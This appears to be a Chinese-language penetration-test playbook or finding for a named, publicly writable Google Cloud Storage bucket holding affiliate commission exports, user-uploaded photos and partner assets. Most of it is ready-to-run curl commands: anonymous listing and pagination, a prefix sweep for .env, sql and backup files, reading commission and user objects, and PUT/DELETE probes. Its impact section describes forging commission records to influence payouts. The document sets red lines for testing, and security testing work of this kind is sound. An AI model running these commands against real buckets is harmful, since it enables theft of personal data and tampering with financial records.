# GCS 桶 arena-affiliates：匿名 List / Read / PUT / DELETE 全开

## 0. 一句话
`storage.googleapis.com/<BUCKET>/` 对 allUsers 授权了 list/viewer/creator/delete，
零凭据可枚举 79 个对象、下载全部内容、写入新对象、删除对象。桶内是联盟结算栈的
`exports/` 结算导出 + `users/<UUID>` 用户上传原件 + `partners/` 合作商素材。

## 1. 前置条件
- 出网可达 `https://storage.googleapis.com`；不需要 Authorization、不需要 Firebase idToken、
  不需要 GCS 签名 URL、不需要任何后台账号。
- 只读部分可全量做；写/删部分必须用自建 prefix，见 §5 红线。

## 2. 匿名列举（定性第一步）
```bash
curl -sk -D headers.txt 'https://storage.googleapis.com/<BUCKET>/?list-type=2&max-keys=1000' -o list.xml
head -1 headers.txt          # HTTP/2 200
grep -m1 'content-type' headers.txt   # application/xml
grep -c '<Contents>' list.xml         # 对象数
grep -o '<Name>[^<]*</Name>' list.xml  # 桶名必须与请求桶一致（防 CDN 回落假阳性）
```
翻页：`IsTruncated=true` 时把 `<NextContinuationToken>` 作为 `&continuation-token=`：
```bash
TOK=$(grep -o '<NextContinuationToken>[^<]*' list.xml | cut -d'>' -f2)
curl -sk "https://storage.googleapis.com/<BUCKET>/?list-type=2&max-keys=1000&continuation-token=$TOK"
```

## 3. 按前缀定位高价值对象
```bash
for p in exports/ partners/ users/ backup/ config/ sql/ .env logs/; do
  echo "== $p"
  curl -sk "https://storage.googleapis.com/<BUCKET>/?list-type=2&prefix=$p&max-keys=1000" \
    | grep -oE '<Key>[^<]+</Key>|<Size>[0-9]+</Size>'
done
```
本靶实测可见：
- `exports/commission-*.json` —— 每条联盟商佣金记录：affiliateId / affiliateCode / accountId /
  commissionRate / balance / currency / status（Approved 等）
- `exports/clicks-*.csv` —— 点击明细
- `users/<UUID>` —— 用户上传原件，content-type 含 image/jpeg、image/png、
  image/x-adobe-dng（单个最大 79,407,634 字节），27 个对象合计约 120MB
- `partners/bet365`、`partners/superbet`、`partners/novibet`、`partners/stake`、`partners/mgm` 等
  30 余个合作商 Logo
- `terms_of_use.pdf`

## 4. 匿名读（对象级取证）
```bash
curl -sk -D - 'https://storage.googleapis.com/<BUCKET>/exports/commission-xxxx.json' | head -c 800
# 200 application/json，返回结算字段
curl -sk -I 'https://storage.googleapis.com/<BUCKET>/users/<UUID>'
# 200
# content-type: image/x-adobe-dng
# content-length: 79407634
# last-modified: ...
```
只读可直接定性为数据暴露；无需落盘大文件，HEAD 拿 content-length + content-type 即可证明可外带。

## 5. 匿名写 / 匿名删（破坏性，按红线执行）
```bash
P="pentest-$(date +%s)"; K="$P/probe.txt"
B="https://storage.googleapis.com/<BUCKET>"

# 写
curl -sk -o /dev/null -w 'PUT=%{http_code}\n' -X PUT --data "anon-write-probe" \
     -H 'Content-Type: text/plain' "$B/$K"
# 期望 200，响应头：x-goog-generation / x-goog-stored-content-length / etag

# 回读确认写生效
curl -sk -w '\nGET=%{http_code}\n' "$B/$K"

# 删（只删自己的 key）
curl -sk -o /dev/null -w 'DELETE=%{http_code}\n' -X DELETE "$B/$K"      # 期望 204
curl -sk -o /dev/null -w 'GET_AFTER=%{http_code}\n' "$B/$K"            # 期望 404
curl -sk "$B/?list-type=2&prefix=$P/" | grep -c '<Contents>'           # 期望 0
```

### 红线
1. 只在 `pentest-<id>/` 自建前缀写，**绝不覆盖既有 key**（同 key PUT 会直接替换原对象，无版本恢复保证）。
2. 验证后必须 DELETE 并复验 prefix 为空。
3. 不得删除/修改 `exports/` 下任何既有导出——那是真实对账数据，改一个字都会污染结算。
4. 写探针正文里不要放 payload、脚本或任何可能被下游解析执行的内容。

## 6. 影响与资金面关联
- 匿名读：用户上传原件（可能含证件/自拍）+ 联盟佣金明细 + 点击明细 → PII 与商业数据暴露。
- 匿名写：可覆盖 `partners/` 素材（前端展示投毒）、污染 `users/` 用户资料；
  若结算/对账任务按前缀消费 `exports/`，伪造 `commission-*.json`（affiliateId/balance/status=Approved）
  即可影响佣金结算判定——但这属于「可能被消费」，需先观察导出文件生成周期与命名递增规律再下结论，
  不得直接声称已改写资金。
- 匿名删：可清除导出/素材，造成对账缺件与业务中断（可用性面）。
- 旁证：桶内已存在非本次实验写入的 `source: anonymous-put` 对象与早期测试探针，
  说明该桶长期处于公开可写状态（最早对象日期 2025-03）。

## 7. 失败判据速查
| 现象 | 判定 |
|---|---|
| 列表 403 / AccessDenied | 匿名 list 关闭，止步 |
| 列表 200 但 body 是 HTML 首页 | CDN/SPA 回落，假阳性 |
| 对象 GET 200 但列表 403 | 只有单对象 public read，非桶级开放 |
| PUT 200 但回读 404 | 边缘缓存/镜像桶，换 key 或换通道 |
| PUT 403 / DELETE 403 | 只给了 viewer，写删面关闭 |
